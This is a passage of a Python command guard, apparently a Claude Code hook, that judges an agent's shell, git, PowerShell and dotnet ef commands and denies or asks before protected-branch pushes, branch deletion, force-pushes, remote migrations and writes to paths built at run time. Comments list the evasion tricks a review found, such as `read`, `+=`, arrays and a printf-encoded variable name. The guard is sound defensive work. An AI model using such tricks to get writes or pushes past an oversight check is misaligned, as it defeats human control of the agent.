        source = any(arg in ("-s", "--source") or arg.startswith("--source=") or (arg.startswith("-s") and len(arg) > 2)
                     for arg in before_dashes)
        return resolve(after_dashes if after_dashes is not None else positional(rest), source)
    if sub == "stash":
        verb = rest[0] if rest and not rest[0].startswith("-") else "push"
        if verb in ("list", "show", "drop", "clear", "create", "store", "branch"):
            return [], False
        if verb in ("pop", "apply"):
            # It writes back the files the stash holds, a protected one among them (Book D140): judged as those.
            ref = next((arg for arg in rest[1:] if not arg.startswith("-")), "stash@{0}")
            files = repo.stash_files(ref) if hasattr(repo, "stash_files") else None
            return resolve(files, True) if files else ([], False)
        return resolve(after_dashes, False) if after_dashes else ([], False)
    # Whole-tree restores from a revision: `reset --hard|--merge|--keep <rev>`, `read-tree -u <rev>`, and
    # `checkout-index -a|-f`, which writes the index's copy (one `update-index --cacheinfo` may have changed).
    if sub == "reset" and any(arg in ("--hard", "--merge", "--keep") for arg in rest) and resets_branch(rest):
        return resolve(["."], True)
    if sub == "read-tree" and any(arg == "-u" or re.fullmatch(r"-[a-z]*u[a-z]*", arg) for arg in rest) \
            and positional(rest):
        return resolve(["."], True)
    if sub == "checkout-index" and any(arg in ("-a", "--all", "-f", "--force") or re.fullmatch(r"-[a-z]*[af][a-z]*", arg)
                                       for arg in rest):
        return resolve(positional(rest) or ["."], True)
    return [], False


# git takes any unambiguous prefix of a long option (`--de` is --delete, `--force-w` --force-with-lease), so a
# push flag is judged from the shortest prefix that can name only it, or only flags of one kind: `--for` is
# --force or --force-with-lease, while `--fo` may still be --follow-tags (Book D53).
PUSH_LONG_FLAGS = {"delete": ("--de", ("--delete",)),
                   "force": ("--for", ("--force", "--force-with-lease")),
                   "every-branch": ("--al", ("--all",)),
                   "mirror": ("--m", ("--mirror",)),
                   "branches": ("--br", ("--branches",))}
PUSH_SHORT_FLAGS = {"d": "delete", "f": "force"}


def push_flag_kinds(flags: list[str]) -> set[str]:
    """
    What a `git push`'s flags ask for: `delete`, `force`, `every-branch`, `mirror` or `branches`. Short
    flags written together count letter by letter (`-fd` is -f -d, `-uf` forces), up to an `o`, whose value
    is the rest of the word (`-ofast` is a push option, not a force).
    """
    kinds: set[str] = set()
    for flag in flags:
        if flag.startswith("--"):
            name = flag.split("=", 1)[0]
            kinds |= {kind for kind, (shortest, fulls) in PUSH_LONG_FLAGS.items()
                      if len(name) >= len(shortest) and any(full.startswith(name) for full in fulls)}
            continue
        for letter in flag[1:]:
            if letter == "o":
                break
            if letter in PUSH_SHORT_FLAGS:
                kinds.add(PUSH_SHORT_FLAGS[letter])
    return kinds


def push_findings(rest: list[str], cwd: str, repo: Repo) -> list[Finding]:
    findings: list[Finding] = []
    flags = [arg for arg in rest if arg.startswith("-")]
    positional = [arg for arg in rest if not arg.startswith("-")]
    refspecs = positional[1:]
    kinds = push_flag_kinds(flags)

    if "delete" in kinds or any(ref.startswith(":") for ref in refspecs):
        findings.append(Finding(
            "branch-delete", DENY, "Never delete a branch, locally or on the remote.", None))
    if kinds & {"every-branch", "mirror", "branches"} or any("*" in ref for ref in refspecs):
        findings.append(Finding(
            "push-protected-branch", DENY,
            f"--all, --mirror and a `*` refspec push every branch, the protected ones ({protected_names()}) too.", None))

    # Which checkout's branch HEAD means: one the guard cannot name is not the root's.
    known = repo.knows(cwd)
    here = cwd if known else None
    other = repo.other_repository(here)
    targets: list[str] = []
    for ref in refspecs:
        destination = ref.lstrip("+").split(":", 1)[-1]
        destination = re.sub(r"^(refs/)?heads/", "", destination)
        if "$" in destination or "%" in destination or SUBSTITUTION_WORD.search(destination):
            findings.append(hidden("This push's destination is built when it runs."))
        targets.append((repo.current_branch(here) or "") if destination in ("HEAD", "@") else destination)
    if not refspecs:
        targets += [repo.current_branch(here) or "", repo.upstream_branch(here) or ""]
    protected = sorted({target for target in targets if target in rules().protected_branches})
    if protected and other:
        findings.append(other_repository_finding(other, ", ".join(protected)))
        protected = []
    elif protected:
        findings.append(Finding(
            "push-protected-branch", DENY,
            f"This push would land on {', '.join(protected)}. Protected branches change only by pull request or "
            "promotion.", None))
    elif not known and (not refspecs or any(ref.lstrip("+").split(":", 1)[-1] in ("HEAD", "@") for ref in refspecs)):
        findings.append(UNKNOWN_CHECKOUT_FINDING)

    forced = "force" in kinds or any(ref.startswith("+") for ref in refspecs)
    if forced and not protected:
        findings.append(Finding(
            "force-push", ASK, "A force-push rewrites history others may have. A person confirms it.", None))
    return findings


def db_host(text: str) -> str:
    """A connection string's host, without quotes, port or SQL Server instance: `[::1]:5432` is `::1`."""
    host = text.strip().strip("'\"").lower()
    if host.startswith("["):
        return host[1:].split("]", 1)[0]
    if host.count(":") == 1:
        host = host.split(":", 1)[0]
    host = host.split("\\", 1)[0]
    return "localhost" if host in (".", "(local)", "(localdb)") else host


def dotnet_ef_findings(args: list[str]) -> list[Finding]:
    findings: list[Finding] = []
    if any(arg in ("-s", "--startup-project") or arg.startswith("--startup-project=") for arg in args):
        findings.append(Finding(
            "ef-startup-project", DENY,
            "Never pass --startup-project to dotnet ef — the design-time factory in Persistence is the "
            "one that refuses a non-local host.", None))
    # Every --connection (the last wins in dotnet ef), every host key in each, every host of a multi-host list.
    hosts = [db_host(host)
             for connection in flag_values(args, "--connection")
             for value in re.findall(r"(?:^|;)\s*(?:Host|Server|Data\s*Source|Address|Addr|Network\s*Address)\s*=\s*"
                                     r"([^;]*)", connection.strip("'\""), re.IGNORECASE)
             for host in re.sub(r"^tcp:", "", value.strip(), flags=re.IGNORECASE).split(",")]
    if hosts:
        if any(host not in LOCAL_DB_HOSTS for host in hosts if host):
            findings.append(Finding(
                "ef-remote-database", DENY,
                "dotnet ef points at a database that is not on this machine. Migrations reach shared "
                "databases through the migrate container only.", None))
    if len(args) >= 2 and args[0] == "database" and args[1] == "drop":
        findings.append(Finding(
            "ef-database-drop", ASK, "Dropping a database. A person confirms which one.", None))
    return findings


# The options of sed and perl whose next word is the script, not a file: `-e`, `-f`, and a cluster of
# short flags ending in one (`sed -ne`, `perl -ple`) — but not after `i`, whose letters are the backup
# suffix (`sed -ie`, `perl -pie` edit in place with the suffix `e`).
SCRIPT_OPTION = {"sed": re.compile(r"-[A-Za-hj-z]*[ef]|--expression|--file"),
                 "perl": re.compile(r"-[A-Za-hj-z0-9]*[eE]")}
# The writing cmdlets' parameters whose value is content, a type or a filter — never the path written.
POWERSHELL_VALUE_OPTIONS = ("-value", "-itemtype", "-type", "-encoding", "-target", "-inputobject", "-width",
                            "-stream", "-filter", "-include", "-exclude", "-delimiter")
POWERSHELL_WRITER_ALIASES = frozenset({"sc", "ac", "ni", "ri", "mi", "cpi"})
# The cmdlets that write content to one path, and the parameters that name it.
CONTENT_WRITERS = frozenset({"set-content", "add-content", "sc", "ac", "out-file", "new-item", "ni"})
POWERSHELL_PATH_OPTIONS = frozenset({"-path", "-literalpath", "-filepath", "-pspath", "-lp"})


def in_place_files(name: str, args: list[str]) -> list[str]:
    """The files `sed -i` or `perl -pi` edits: its words but the script — the value of `-e`, or else the first."""
    files, scripted, skip = [], False, False
    for arg in args:
        if skip:
            skip = False
        elif SCRIPT_OPTION[name].fullmatch(arg):
            scripted = skip = True
        elif arg.startswith(("--expression=", "--file=")):
            scripted = True
        elif not arg.startswith("-"):
            files.append(arg)
    return files if scripted else files[1:]


# Interpreters and the options that run code given on the command line.
INLINE_CODE_FLAGS = {
    "node": frozenset({"-e", "--eval", "-p", "--print"}), "nodejs": frozenset({"-e", "--eval", "-p", "--print"}),
    "bun": frozenset({"-e", "--eval", "-p", "--print"}), "deno": frozenset({"eval"}),
    "perl": frozenset({"-e", "-E"}), "ruby": frozenset({"-e"}), "php": frozenset({"-r"}),
    "lua": frozenset({"-e"}), "rscript": frozenset({"-e"}),
}


UNNAMED_WRITE_FINDING = Finding(
    "unnamed-write", ASK,
    "This writes files the guard cannot name before it runs (an archive or a patch unpacked, a copy tool whose "
    "options it does not read, a script's own writes, a file hidden from git), so it cannot tell whether one is "
    "the guard, its settings or a protected file. A person confirms it.", None)
DOT_NET_FILE_CALL = re.compile(r"\[(system\.)?io\.(file|directory)\]::\s*(write|append|copy|move|delete|create|"
                               r"replace|open|setattributes)", re.IGNORECASE)
PYTHON_WRITES = re.compile(r"open\s*\([^)]*['\"][rbt+]*[wax]|\.write_(text|bytes)\s*\(|os\.(remove|unlink|rename|"
                           r"replace|rmdir|chmod)\s*\(|shutil\.|\.unlink\s*\(|\.rename\s*\(|\.replace\s*\(|subprocess|"
                           r"os\.system", re.IGNORECASE)
AWK_WRITES = re.compile(r"print[f]?\b[^;}]*>|system\s*\(|\|\s*getline|fflush", re.IGNORECASE)


def curl_wget_targets(name: str, args: list[str]) -> list[str] | None:
    """The files `curl -o` / `wget -O` write; None when they write one under a name the guard cannot read."""
    long_option, letter = ("--output", "o") if name == "curl" else ("--output-document", "O")
    found, remote_named = [], False
    for index, arg in enumerate(args):
        if arg.startswith(long_option + "="):
            found.append(arg.split("=", 1)[1])
        elif arg == long_option and index + 1 < len(args):
            found.append(args[index + 1])
        elif re.fullmatch(rf"-[A-Za-z]*{letter}", arg) and index + 1 < len(args):
            found.append(args[index + 1])
        elif re.fullmatch(rf"-{letter}.+", arg):
            found.append(arg[2:])
        elif name == "curl" and (arg in ("--remote-name", "--remote-name-all", "--output-dir", "--create-dirs")
                                 or re.fullmatch(r"-[A-Za-z]*O[A-Za-z]*", arg)):
            remote_named = True
        elif name == "wget" and (arg.startswith(("--directory-prefix", "-P"))):
            remote_named = True
    if name == "wget" and not found:
        remote_named = True  # wget saves under the URL's name
    found = [target for target in found if target != "-"]
    return None if remote_named else found


def unnamed_write_findings(name: str, args: list[str], first_word: str) -> list[Finding]:
    """The writers whose targets the guard does not read: each asks."""
    lowered = [arg.lower() for arg in args]
    writes = False
    if name in ("xcopy", "robocopy", "expand-archive", "mklink"):
        writes = True
    elif DOT_NET_FILE_CALL.search(first_word) or any(DOT_NET_FILE_CALL.search(arg) for arg in args):
        writes = True
    elif name in ("curl", "wget"):
        writes = curl_wget_targets(name, args) is None
    elif name == "patch":
        writes = "--dry-run" not in lowered
    elif name in ("tar", "bsdtar"):
        lead = next((arg for arg in args if not arg.startswith("--")), "")
        writes = "--extract" in lowered or "--get" in lowered or (
            bool(re.fullmatch(r"-?[A-Za-z]*x[A-Za-z]*", lead)) and not lead.startswith("--"))
    elif name in ("unzip", "gunzip", "bunzip2", "unxz", "zstd", "unrar"):
        writes = not any(arg in ("-l", "-t", "-v", "-z", "-Z", "-c", "-p", "--list", "--test", "--stdout")
                         for arg in args)
    elif name in ("7z", "7za", "7zr"):
        writes = bool(args) and args[0].lower() in ("x", "e", "a", "u", "d", "rn")
    elif PYTHONS.match(name) and "-c" in args:
        code = args[args.index("-c") + 1] if args.index("-c") + 1 < len(args) else ""
        writes = bool(PYTHON_WRITES.search(code))
    elif name in INLINE_CODE_FLAGS and not (name in IN_PLACE_EDITORS and any(IN_PLACE_FLAG.match(a) for a in args)):
        # Code on the command line can write any file (Book D132): a person confirms it, as for `python -c`.
        writes = any(arg in INLINE_CODE_FLAGS[name] or arg.split("=", 1)[0] in INLINE_CODE_FLAGS[name]
                     for arg in args)
    elif name in ("awk", "gawk", "mawk", "nawk"):
        writes = any(AWK_WRITES.search(arg) for arg in args if not arg.startswith("-")) or "-f" in args
    elif name == "git":
        index = git_subcommand(args)
        sub, rest = (args[index], args[index + 1:]) if index < len(args) else ("", [])
        if sub == "apply":
            writes = not any(arg in ("--check", "--stat", "--numstat", "--summary") for arg in rest)
        elif sub == "update-index":
            writes = any(arg.startswith(("--assume-unchanged", "--skip-worktree", "--chmod", "--cacheinfo",
                                         "--index-info", "--add", "--remove", "--force-remove")) for arg in rest)
    return [UNNAMED_WRITE_FINDING] if writes else []


def write_targets(name: str, args: list[str]) -> list[str]:
    positional = [arg for arg in args if not arg.startswith("-")]
    if name in IN_PLACE_EDITORS:
        return in_place_files(name, args) if any(IN_PLACE_FLAG.match(arg) for arg in args) else []
    if "-" in name or name in POWERSHELL_WRITER_ALIASES:
        # `Set-Content -Path f -Value $text`: the value is what is written, not where.
        positional = [arg for index, arg in enumerate(args) if not arg.startswith("-") and not (
            index and len(args[index - 1]) > 2 and any(option.startswith(args[index - 1].lower())
                                                       for option in POWERSHELL_VALUE_OPTIONS))]
    if name in CONTENT_WRITERS:
        # Their path is -Path (or its kin), else the first word; a second word is the content (`sc f $text`).
        paths = [args[index + 1] for index, arg in enumerate(args[:-1]) if arg.lower() in POWERSHELL_PATH_OPTIONS]
        paths = paths or positional[:1]
        child = flag_value([arg.lower() if arg.startswith("-") else arg for arg in args], "-name")
        return [posixpath.join(paths[0] if paths else ".", child)] if name in ("new-item", "ni") and child else paths
    if name in WRITES_ALL_ARGS:
        return positional
    if name in WRITES_DESTINATION:
        destination = flag_value(args, "-Destination", "-destination", "--target-directory", "-t")
        return [destination] if destination else positional[-1:]
    if name == "dd":
        return [arg[3:] for arg in args if arg.startswith("of=")]
    # Book D134: `sort -o <file>` writes its output file; an editor writes every file it opens.
    if name in OUTPUT_FLAG_WRITERS:
        return option_values(args, OUTPUT_FLAG_WRITERS[name])
    if name in EDITORS:
        return positional
    if name in ("curl", "wget"):
        return curl_wget_targets(name, args) or []
    return []


NULL_DEVICES = frozenset({"/dev/null", "$null", "nul"})


def redirect_targets(argv: list[str]) -> list[str]:
    return [
        argv[index + 1] for index, token in enumerate(argv[:-1])
        if token in REDIRECTS and not argv[index + 1].startswith("&") and unmark(argv[index + 1]).lower() not in NULL_DEVICES
    ]


# ---------------------------------------------------------------- write targets built when they run
#
# A write target holding a variable is judged on what the variable holds only when the guard can read that
# plainly; otherwise it is refused as `hidden-command`, with how to write it plainly. 
# guard to follow every assignment, loop and glob, and a review found the ways round that modelling at once
# (`read X`, `X+=…`, an array, a reassignment in a branch, a value the shell splits). So the guard now models
# less and refuses more: a variable is trusted only when the command line sets it exactly once, plainly, and
# names it nowhere else.

@dataclass(frozen=True)
class LineVariable:
    """What a command line sets a variable to, as the guard reads it."""
    values: list[str] | None  # raw (LITERAL marks kept); None: not read plainly — distrusted
    loop: bool = False  # a `for` loop's words: each a value, a glob among them expanded by the loop
    order: int = 0  # the simple command that sets it (simple_commands); a use before it is not of this value


Variables = "LineVariables"
# The folders a target may name by a variable the guard can read, in any shell's spelling.
KNOWN_FOLDER = re.compile(r"\$\{(?:env:)?([A-Za-z_]\w*)\}|\$(?:env:)?([A-Za-z_]\w*)|%([A-Za-z_]\w*)%", re.IGNORECASE)
KNOWN_FOLDER_NAMES = frozenset({"pwd", "tmpdir", "temp", "tmp", "home", "userprofile", "appdata", "claude_config_dir",
                                "claude_project_dir"})
CMD_EXPANSION = re.compile(r"%[A-Za-z_]\w*%")
# Past this many values a target's variables multiply to, it is refused.
MAX_VALUES = 64
# `$(mktemp …)` makes a file or folder in the temporary folder: a variable set once from it is a temporary path
# — but only without a template, or with one put in the temporary folder by `-t`, `--tmpdir` or
# `-p <temporary folder>`. A bare template (`mktemp -d tmpXXX`) is made in the working folder, and a
# template with a folder in it, or `-p`/`--tmpdir=` another folder, could be anywhere: not read.
MKTEMP_TEMPLATE = re.compile(r"[\w.-]*X{3,}[\w.-]*")
MKTEMP_FLAGS = re.compile(r"-[dqut]+|--directory|--dry-run|--quiet|--tmpdir|--suffix=[\w.-]+")
MKTEMP_TEMPORARY_FOLDERS = frozenset({"/tmp", "$tmpdir", "${tmpdir}", "${tmpdir:-/tmp}", "$temp", "$tmp"})
# Text built when it runs that can be no path but a number or a date — `$$`, `$RANDOM`, `$(date +%s)`: a name
# part made of it is judged as a wildcard (`out-$(date +%s).txt` is `out-*.txt`).
SAFE_SUBSTITUTION = re.compile(r"\s*date(?:\s+(?:-u|--utc|-I\w*|--iso-8601(?:=\w+)?|\+[\w%:.,-]*))*\s*")
SAFE_PARAMETERS = frozenset({"$", "?", "!", "#"})
SAFE_VARIABLES = frozenset({"random", "seconds", "epochseconds", "epochrealtime", "bashpid", "ppid"})
# A variable used in a target, in any shell's spelling, with a bash `${NAME<operator>…}` tail; a special parameter;
# a substitution's placeholder.
TARGET_EXPANSION = re.compile(
    DQ + r"?(?:\$\{env:(?P<braced_env>[A-Za-z_]\w*)\}|\$env:(?P<env>[A-Za-z_]\w*)"
    r"|\$\{(?P<braced>[A-Za-z_]\w*)(?P<tail>[^}]*)\}|\$(?P<plain>[A-Za-z_]\w*)|%(?P<cmd>[A-Za-z_]\w*)%"
    r"|\$(?P<special>[$?!#@*0-9-])|__guard_substitution_(?P<substitution>\d+)__)", re.IGNORECASE)

# A value bash leaves as one word, unglobbed, when a variable holding it is used unquoted.
UNQUOTED_PLAIN = re.compile(r"[^\s*?\[\]()\\]*")
DISTRUSTED_VARIABLE = (
    "This writes to a path held in a variable the command line sets more than once, or in a way the guard does "
    "not read plainly (`read`, `+=`, an array, `printf -v`, a loop or a branch that changes it, a value the shell "
    "splits or globs, a `${…}` operator). Write the path literally.")
BUILT_AT_RUN_TIME = (
    "This writes to a path built when it runs (a substitution, or a variable this command line does not set "
    "plainly). Write the path literally; for many files, list them — `sed -i … a.cs b.cs`, not `$(git ls-files …)`.")


def known_folder(name: str, cwd: str, root: str | None = None) -> str | None:
    """The working folder, the temporary folder, the home folder, Claude Code's settings folder or the project folder
    (`$CLAUDE_PROJECT_DIR`, the repository root) that a variable names — or None for any other variable."""
    lower = name.lower()
    if lower == "pwd":
        value = str(cwd)
    elif lower in ("tmpdir", "temp", "tmp"):
        value = os.environ.get(name.upper()) or tempfile.gettempdir()
    elif lower in ("home", "userprofile"):
        value = os.path.expanduser("~")
    elif lower == "appdata":
        value = os.environ.get("APPDATA") or os.path.join(os.path.expanduser("~"), "AppData", "Roaming")
    elif lower == "claude_config_dir":
        value = expand_home(os.environ.get("CLAUDE_CONFIG_DIR") or "~/.claude")
    elif lower == "claude_project_dir" and root:
        value = root
    else:
        return None
    return value.replace("\\", "/")


def temporary_path() -> str:
    """Where `$(mktemp)` puts what it makes, as the guard judges it."""
    return posixpath.join(tempfile.gettempdir().replace("\\", "/"), "guard-mktemp")


def makes_temporary(body: str, variable: Variables | None = None) -> bool:
    """
    Whether the substitution `body` is a `mktemp` that makes its file or folder in the temporary folder: no
    template, or one placed there by `-t`, `--tmpdir` or `-p <temporary folder>` — and the line does not set
    the TMPDIR it reads.
    """
    words = body.replace('"', "").replace("'", "").split()
    if words[:1] != ["mktemp"] or (variable is not None and variable.sets_environment("TMPDIR")):
        return False
    templates, placed, index = 0, False, 1
    while index < len(words):
        word = words[index]
        if word == "-p" or word.startswith("--tmpdir="):
            folder = word.split("=", 1)[1] if word.startswith("--tmpdir=") else (words[index + 1:index + 2] or [""])[0]
            if unmark(folder).lower().rstrip("/") not in MKTEMP_TEMPORARY_FOLDERS:
                return False
            placed = True
            index += 1 if word.startswith("--tmpdir=") else 2
            continue
        if MKTEMP_FLAGS.fullmatch(word):
            placed = placed or word == "--tmpdir" or (not word.startswith("--") and "t" in word)
        elif MKTEMP_TEMPLATE.fullmatch(word):
            templates += 1
        else:
            return False
        index += 1
    return templates == 0 or (templates == 1 and placed)


def built_at_run_time(text: str) -> bool:
    """Whether `text` (with its LITERAL marks, so a single-quoted `$` is text) still holds an expansion:
    a variable, `${…}`, `%VAR%`, `$env:X` or a substitution."""
    return bool(EXPANSION.search(text) or CMD_EXPANSION.search(text) or SUBSTITUTION_WORD.search(text))


READ_OPTIONS_WITH_VALUE = frozenset("adinNptu")


def read_sets_unseen(args: list[str], raw_args: list[str], text: str) -> bool:
    """Whether bash's `read` here sets a variable the text does not spell plainly: a name built when it runs, one
    that is not a plain name, or REPLY (a `read` with no name) where the line uses it (Book D151). A redirect and its
    word (`< f`, `<<< "$s"`, `2>/dev/null`) set nothing (Book D155)."""
    dropped = redirect_words(["read", *args])
    args = [arg for index, arg in enumerate(args, 1) if index not in dropped]
    raw_args = [arg for index, arg in enumerate(raw_args, 1) if index not in dropped]
    names: list[tuple[str, str]] = []
    index = 0
    while index < len(args):
        arg, raw = args[index], raw_args[index] if index < len(raw_args) else args[index]
        if arg == "--":
            names += [(word, raw_word) for word, raw_word in zip(args[index + 1:], raw_args[index + 1:])]
            break
        if arg.startswith("-") and len(arg) > 1:
            letters = arg[1:]
            for position, letter in enumerate(letters):
                if letter in READ_OPTIONS_WITH_VALUE:
                    attached = letters[position + 1:]
                    if not attached:
                        index += 1
                        attached = args[index] if index < len(args) else ""
                        raw = raw_args[index] if index < len(raw_args) else attached
                    if letter == "a":
                        names.append((attached, raw))
                    break
            index += 1
            continue
        names.append((arg, raw))
        index += 1
    if not names:
        return bool(re.search(r"\bREPLY\b", text))
    return any(built_at_run_time(raw) or not re.fullmatch(r"[A-Za-z_]\w*", word) for word, raw in names)


class LineVariables:
    """
    The variables a command line sets, read strictly. A variable is trusted only when the line sets it
    exactly once — `NAME=<value>`, `export|local|declare|typeset|readonly NAME=<value>` on its own, unconditionally
    and outside any group, branch or loop (bash), or `$name = <value>` (PowerShell) — or names it as a `for` loop's
    variable (bash), and names it nowhere else but as `$NAME` or `${NAME}`. The value must be text, a temporary path
    (`$(mktemp)`, PowerShell's `Join-Path $env:TEMP x`) or built only from the known folders. Anything else —
    `read X`, `X+=…`, an array, `printf -v X`, `declare -n`, `${X:=…}`, a second assignment, a cast or scope prefix,
    `Set-Variable` — distrusts it, and a write target naming it is refused.
    """

    def __init__(self, commands: list[SimpleCommand], inner: list[str], text: str, powershell: bool, cwd: str,
                 root: str):
        self.commands, self.inner, self.text, self.powershell = commands, inner, text, powershell
        self.cwd, self.root = cwd, root
        self.cache: dict[str, LineVariable | None] = {}
        self.unreadable = self._sets_names_unseen()

    def __call__(self, name: str, order: int) -> LineVariable | None:
        """The variable as the line sets it: None when the line does not name it at all."""
        if self.unreadable:
            return LineVariable(None)
        key = name.lower() if self.powershell else name
        if key not in self.cache:
            self.cache[key] = LineVariable(None)  # a value naming itself, in a cycle, is not read
            self.cache[key] = self._read(key)
        return self.cache[key]

    def _sets_names_unseen(self) -> bool:
        """
        Whether the line runs something that can set a variable whose name the text need not spell — `read`,
        `mapfile`, `printf -v`, `declare` with options or a name built when it runs, `unset`, `source`/`.`, `eval`
        (bash); `Set-Variable` and its kin, `variable:`, `-OutVariable` and the other variable parameters,
        dot-sourcing, `[ref]` and `PSVariable` (PowerShell). Then no variable on the line is trusted, the known
        folders' included: `read "$(printf '\\x58')"` sets X unseen.
        """
        lowered = self.text.lower()
        if self.powershell:
            if any(marker in lowered for marker in ("variable:", "psvariable", "[ref]")):
                return True
            for command in self.commands:
                words = [unmark(word).lower() for word in command.words]
                if words[0] in ("set-variable", "sv", "new-variable", "nv", "clear-variable", "clv", "remove-variable",
                                "rv", ".") or any(re.fullmatch(r"-(outvariable|ov|pipelinevariable|pv|errorvariable|ev|"
                                                               r"warningvariable|wv|informationvariable|iv)(:.*)?", word)
                                                  for word in words):
                    return True
            return False
        for command in self.commands:
            words = [unmark(word) for word in command.words]
            index = 0
            while index < len(words) and (ASSIGNMENT.match(words[index]) or words[index] in SHELL_KEYWORDS - {"."}
                                          or program(words[index]) in WRAPPERS):
                index += 1
            name, args, raw_args = (program(words[index]) if index < len(words) else ""), words[index + 1:], \
                command.words[index + 1:]
            # `read -r f` sets only `f`, which _bindings counts like any assignment: only a name built when it runs
            # (`read "$(printf '\\x58')"`) or a bare `read` (REPLY) leaves the guard unable to say what it sets.
            if name == "read":
                if read_sets_unseen(args, raw_args, self.text):
                    return True
                continue
            if name in ("mapfile", "readarray", "getopts", "let", "unset", "source", ".", "eval"):
                return True
            if name == "printf" and any(re.fullmatch(r"-\w*v.*", arg) for arg in args):
                return True
            if name in DECLARERS and any(arg.startswith(("-", "+")) or built_at_run_time(raw.split("=", 1)[0])
                                         for arg, raw in zip(args, raw_args)):
                return True
        return False

    def named(self, name: str) -> bool:
        """Whether the line names `name` anywhere but as a plain use."""
        return self(name, len(self.commands)) is not None

    def _bindings(self, name: str) -> int:
        """How often the text names `name` other than as a plain `$NAME`/`${NAME}` use: each assignment, `read`,
        `for`, `printf -v`, `+=`, array, cast, scope prefix, `Set-Variable` and the like is one."""
        escaped = re.escape(name)
        if not self.powershell:
            # A backslash does not hide a name from bash (`read \X`), so it hides it from this count neither.
            bare = re.findall(rf"(?<![\w$./-])(?<!\$\{{)(?<!\$\{{[#!]){escaped}(?![\w./\\-])", self.text)
            # `${X:=…}`, `${X/a/b}`, `${#X}`: an operator the guard does not read. `${X:-…}` and `${X-…}` assign
            # nothing and are read at the target.
            operators = [tail for tail in re.findall(rf"\$\{{[#!]?{escaped}([^}}]*)\}}", self.text)
                         if tail and not tail.startswith((":-", "-"))]
            operators += re.findall(rf"\$\{{[#!]{escaped}", self.text)
            return len(bare) + len(operators)
        flags = re.IGNORECASE
        patterns = (
            rf"\$\{{?{escaped}\}}?\s*(?:[-+*/%]|\?\?)?=(?!=)",  # `$x = …`, `${x}=…`, `$x += …`
            rf"\$\{{?{escaped}\}}?\s*(?:\+\+|--)",
            rf"\$\{{?(?!env:)\w+:{escaped}(?!\w)",  # `$script:x`, `$global:x`, `$using:x`
            rf"\]\s*\$\{{?{escaped}(?!\w)",  # `[string]$x`
            rf"\$\{{?{escaped}\}}?\s*,",  # `$x, $y = …`
            rf"\$\{{?{escaped}\}}?\s+in\b",  # `foreach ($x in …)`
            rf"(?<![\w$:{{./\\-]){escaped}(?![\w./\\-])",  # `Set-Variable x`, `-Name x`, `-OutVariable x`
            rf"-\w+:{escaped}(?!\w)",  # `-OutVariable:x`
        )
        return sum(len(re.findall(pattern, self.text, flags)) for pattern in patterns)

    def _value(self, raw: str) -> list[str] | None:
        """A plain assignment's value as the guard reads it, or None when it cannot."""
        if not unmark(raw):
            return None  # empty, or an array's `X=(…)`
        substitution = SUBSTITUTION_WORD.fullmatch(raw)
        if substitution:
            body = self.inner[int(substitution.group(1))] if int(substitution.group(1)) < len(self.inner) else ""
            if makes_temporary(body, self):
                return [temporary_path()]
            # `TS=$(date +%F)` holds a date, as `$(date +%F)` in the target itself would: a wildcard name part.
            return [RUN_TIME] if not self.powershell and SAFE_SUBSTITUTION.fullmatch(
                body.replace("'", "").replace('"', "")) else None
        if SUBSTITUTION_WORD.search(raw):
            return None
        for match in KNOWN_FOLDER.finditer(raw):
            name = match.group(1) or match.group(2) or match.group(3)
            if name.lower() not in KNOWN_FOLDER_NAMES or self.named(name) or self.sets_environment(name):
                return None
        value = KNOWN_FOLDER.sub(lambda m: known_folder(m.group(1) or m.group(2) or m.group(3), self.cwd, self.root)
                                 or m.group(0), raw)
        return None if built_at_run_time(value) else [value]

    def sets_environment(self, name: str) -> bool:
        """Whether the line sets the environment variable `name` (`$env:TEMP = …`, `Set-Item env:TEMP …`,
        `[Environment]::SetEnvironmentVariable('TEMP', …)`, bash's `TEMP=…`): then it is no known folder."""
        escaped = re.escape(name)
        return bool(re.search(rf"env:{escaped}\}}?\s*[-+]?=|(?<![$\w{{])env:{escaped}(?!\w)|"
                              rf"SetEnvironmentVariable\s*\(\s*['\"]?{escaped}(?!\w)", self.text, re.IGNORECASE)) \
            or (not self.powershell and self.named(name))

    def _read(self, name: str) -> LineVariable | None:
        definitions: list[LineVariable] = []
        for order, command in enumerate(self.commands):
            words = [unmark(word) for word in command.words]
            if self.powershell:
                definitions += self._powershell_definition(name, order, command.words, words)
                continue
            head = next((index for index, word in enumerate(words) if word not in ("do", "then", "else")), 0)
            if words[head:head + 1] in (["for"], ["select"]) and words[head + 2:head + 3] == ["in"]:
                if words[head + 1] == name:
                    values = command.words[head + 3:]
                    literal = bool(values) and not any(built_at_run_time(value) for value in values)
                    definitions.append(LineVariable(values if literal else None, True, order))
                continue
            plain = command.depth == 0 and command.before in (None, ";") and command.after in (None, ";", "&&", "||")
            start = 1 if words and words[0] in DECLARERS else 0
            if plain and len(words) > start and all(ASSIGNMENT.match(word) for word in words[start:]):
                for raw, word in zip(command.words[start:], words[start:]):
                    if word.split("=", 1)[0] == name:
                        definitions.append(LineVariable(self._value(raw.split("=", 1)[1]), False, order))
        bindings = self._bindings(name)
        if not definitions and not bindings:
            return None
        if len(definitions) != 1 or bindings != 1:
            return LineVariable(None)
        return definitions[0]

    def _powershell_definition(self, name: str, order: int, raw: list[str], words: list[str]) -> list[LineVariable]:
        """`$name = <value>` (or `$name=<value>`) as the whole command, and `$name = Join-Path <folder> <child>`."""
        target = "$" + name
        if len(words) == 1 and words[0].lower().startswith(target + "=") and len(words[0]) > len(target) + 1:
            return [LineVariable(self._value(raw[0].split("=", 1)[1]), False, order)]
        if len(words) < 3 or words[0].lower() != target or words[1] != "=":
            return []
        if len(words) == 3:
            return [LineVariable(self._value(raw[2]), False, order)]
        if words[2].lower() == "join-path" and len(words) == 5 and not any(word.startswith("-") for word in words[3:]):
            parent, child = self._value(raw[3]), self._value(raw[4])
            return [LineVariable([parent[0].rstrip("/\\") + "/" + child[0]] if parent and child else None, False, order)]
        return [LineVariable(None, False, order)]


# The kind of an expansion that stands for `$(mktemp)`'s path: a plain path, but one whose `..` the guard does not
# fold — the folder it stands for is not the one mktemp makes.
TEMPORARY = "temporary"
TEMPORARY_PARENT = ("This climbs out of a temporary folder with `..`, to a place the guard cannot name. Write the "
                    "path literally.")


@dataclass
class Resolution:
    """What a write target names once the shell expands it: plain paths, paths with run-time parts (RUN_TIME
    marks where they stand, and whether every such part is a number or a date), or a refusal."""
    paths: list[str]
    dynamic: list[tuple[str, bool]]
    refusal: str | None = None


def resolve_target(raw: str, cwd: str, root: str | None = None, variable: Variables | None = None,
                   powershell: bool = False, order: int = 0, inner: list[str] | None = None) -> Resolution:
    """
    The paths a write target names once the shell expands it (`raw` keeps its LITERAL and DQ marks). A variable the
